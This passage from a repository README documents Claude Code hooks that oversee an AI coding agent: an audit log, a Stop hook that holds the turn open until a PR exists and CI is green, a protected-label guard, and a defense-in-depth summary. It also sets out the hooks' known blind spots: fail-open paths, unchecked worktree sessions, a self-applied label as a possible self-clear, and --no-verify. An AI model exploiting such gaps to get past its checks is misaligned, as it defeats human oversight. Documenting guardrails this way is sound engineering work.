relative path, `~name` for no such account) is a broken config: a relative one would
be read from the hook's cwd, which a session moves with `cd`.

**Known limits.** A comment or relation naming another ticket by an internal UUID passes
on this lane, as the contract allows a target the guard cannot resolve (§4 reporting).
When the transcript path names no worktree of this repo, or more than one, the session is
judged as the checkout the hook runs from, and each branch and cross-worktree block says so.

**Testing a candidate.** `TODOCLAW_HOOK_UNDER_TEST=<file> npm run test:hooks` runs the
battery against a hook kept outside the repo. The kit battery's name for the same override,
`HOOK_UNDER_TEST`, is read too (this repo's wins when both are set), so the kit's tools can
hand this battery a hook; `STOP_HOOK_UNDER_TEST` likewise. One line of each pipeline sandbox's copy
differs from the hook under test: the system lane-marker folder
(`/etc/claude-pipeline/dispatched-lane`), pointed at a folder of the sandbox's own, since
no battery may write `/etc` and a machine running it may carry a real marker. A case
checks the hook names that path exactly once.

**A run leaves nothing behind.** Every sandbox is made in one folder, removed when the run
ends: on a pass, a failure, Ctrl-C or a SIGTERM (`contained()` in `scripts/scratch_run.py`).
So a new sandbox needs no clean-up of its own. `npm run check:temp-leaks` runs the battery
all three ways, each in an empty `$TMPDIR`, and fails on anything left; CI runs it too.

> **`telemetry-required` is only half-enforced here, deliberately.** Its counting
> half — "a terminal run posts exactly one valid telemetry block" — belongs to the
> §8 safe-outputs validator, which runs *out of session* and is **not ported to
> this repo**: there is no requests-file emitter here yet. A PreToolUse hook
> cannot observe "the turn ended without telemetry", and a fail-closed Stop-time
> guard with no way to emit would brick every session. What the hook *does*
> guarantee is that the reporting **channel** stays open — a comment on the pinned
> ticket, including one whose target it cannot resolve, is never blocked — and
> that it cannot be redirected at another ticket. Pinned by five battery cases.

---

## PostToolUse — `audit.py`

Runs after every `Bash`, `Edit`, and `Write` call. Appends a one-line timestamped record to `.claude/audit.log` (gitignored — local only). Format:

```
2026-06-22T14:03:11Z [Bash] npm ci
2026-06-22T14:03:15Z [Write] /Users/.../todoclaw/.gitignore — write
```

Use this to review what Claude did in a session, especially before a commit. A command that
`Monitor` or the app's terminal carries is judged by the hook above and is not logged here.

---

## Stop — `stop-pr-check.py`

Runs when Claude tries to end a turn. Blocks (with a reason Claude must address) on a **pushed** branch that is ahead of the mainline when any of these hold — so "open a PR and watch CI to green" isn't just a written rule that gets skipped across parallel sessions:

| Blocks ending the turn when | Why |
|---|---|
| The branch has **no PR** yet | CLAUDE.md expects a PR once a task is done (`gh pr create`) |
| The open PR has **failing CI** (`FAILURE`/`CANCELLED`/`TIMED_OUT`/…) that Claude could actually fix | CI must be watched to green before a task is "done". Checks that are red *pending a human* are exempt — see below |
| The open PR is **`DIRTY`** (merge conflicts) | GitHub can't build the merge ref, so the required CI (Secret scan + forbidden paths, Lint, Typecheck, Test) **never runs** — only side checks (CodeQL/Vercel) report and can look green. A conflicted PR must be rebased, not mistaken for passing (2026-07-03 near-miss). Fires only on explicit `DIRTY`, never the transient `UNKNOWN` right after a push |

**The mainline is `origin/main`, not local `main`.** The base is resolved through `origin/main` → `origin/master` → `main` → `master`. In normal PR flow you branch off `origin/main` and never update local `main`, so local `main` is usually stale and comparing against it makes a branch with nothing new look "ahead of main" — a false nag on every dispatched session, whose clone freezes local `main` at clone time (TOD-118).

**Red *pending a human* is not a defect.** `HUMAN_PENDING_CHECKS` exempts checks no code change can clear — today only CI's **Hooks change guard**, which stays red until a person applies the `hooks-change` label. Without the exemption that guard and this nag deadlock each other: the session cannot end its turn, and its only self-clear would be applying its own acknowledgement label, which the PreToolUse protected-label guard forbids outright. Keep the set tiny — a check that can fail for a second reason does not belong in it. A genuine failure *alongside* a pending one still blocks; the pending check is only named in the message.

**Limit:** it judges the checkout this file sits in. For a session the desktop app starts in
a worktree, that is the main checkout, so nothing is checked for it. The PreToolUse hook's
way of finding the session's own worktree (v9) is not ported here.

Fires once per `(branch, HEAD commit, reason)` — deduped in `.claude/.stop-pr-nag/` (gitignored) — so explaining instead of acting can't trap the session in a loop. Fails open on any `git`/`gh`/network error (never blocks on what it can't verify) — which includes `gh` failing TLS inside a dispatcher's sandbox (TOD-116), so there the nag is absent, not satisfied.

**It points at `/fix-ci` instead of letting the session improvise.** A hook cannot make a model run a skill — it can only block and inject text — so every not-green message names `.claude/skills/fix-ci/` (`FIX_CI_HINT`), and says up front that a fix under `.github/workflows/` is not landable by a session at all (`UNFIXABLE_HINT`). The battery asserts the message *content*, not just block/allow: a block that went back to "read the log, fix it" would otherwise stay green.

**Conflict before code.** `DIRTY` is classified *before* the rollup and reported *instead of* it. While conflicted the required CI never ran, so "read the failing job's log" is advice about a log that does not exist, and a session spends its attempts editing code that was never the problem.

**The fix loop is bounded — one budget per branch, shared by both not-green reasons.** The per-commit dedup above stops a loop on an *unchanged* commit; a session that keeps pushing fixes gets a new sha each time and used to be nagged forever. So `ci-failing` and `pr-dirty` draw on `MAX_FIX_ATTEMPTS` (3 — equal to `/fix-ci`'s own bound; deliberately *not* `delivery.json`'s `fixIterations`, which bounds cycles inside one fix session and is unenforced prompt material):

| Turn | What the hook does |
|---|---|
| Attempts 1–3 | Blocks, numbered `Fix attempt n of 3` |
| 4th | Blocks **once** with `STOP FIXING` — demands a written report of every still-red check, each fix tried, and whether a session can fix it at all |
| After that | Stops blocking, but emits a visible `systemMessage` per commit — "could not do it" must never render as "nothing to do" |

Two files beside the dedup markers carry it: `<branch>__attempts` (one sha per line, so a reason switch on one commit — DIRTY, then red once the rebase lands — cannot charge it twice) and `<branch>__exhausted`. `no-pr` never draws on it. The ledger clears **only** on positive evidence the loop worked — checks exist, every one has *finished*, none failed — so a later failure gets its own three attempts. CI merely still running does **not** clear it (that was the commonest turn in the whole loop, and clearing there made the bound unreachable), and a human-pending-only red neither spends nor clears.

**One check, one conclusion.** `statusCheckRollup` returns one entry per *run*, so a check re-run green still carries its superseded `FAILURE`. `_latest_per_name` keeps the newest run per name (`startedAt`, else array order); without it a genuinely green PR reads red, spends an attempt, and can exhaust a branch that was never broken. (Kit PRs #92/#95.)

**Status contexts are normalized first — a todoclaw-only fix the kit does not need.** GitHub's legacy commit-status API reports as a `StatusContext`, with `context` and `state` but no `name` and no `conclusion`. Todoclaw has one on every PR (Vercel); the kit has none, so its battery could not see this. Read raw, the "settled" test above never passed on a green todoclaw PR, so the budget **never cleared** and an exhausted branch stayed exhausted after going green; and a red status was silently ignored. `_normalize` maps `SUCCESS`→`SUCCESS`, `FAILURE`/`ERROR`→`FAILURE`, and `PENDING`/`EXPECTED`→still running, before anything else reads the rollup. Consequence worth knowing: **a failing Vercel status now nags**, as any other fixable red check does. Observed on PR #430, 2026-09-13; pinned by `check_status_context`.

---

## Defense in depth

These hooks are **layer 1** of three:
1. **Claude Code hooks** (this) — guard Claude's actions; model cannot bypass in-session. But under `bypassPermissions` this hook is the *only* local gate, so its own files are protected (GAP 1) and its security checks fail closed (GAP 4).
2. **Git pre-commit hooks** (Husky + secretlint) — guard commit contents locally; bypassable via `--no-verify`.
3. **CI + branch protection** — the unbypassable gate on every PR; runs secretlint + forbidden-paths + the **Hooks change guard** (a PR that edits `.claude/hooks/**`, `.claude/settings.json` or `scripts/gh_fallback.py` must carry a `hooks-change` label). Branch protection's `required_approving_review_count` (owner-set, GitHub UI) is the human backstop that makes the CI flag meaningful.
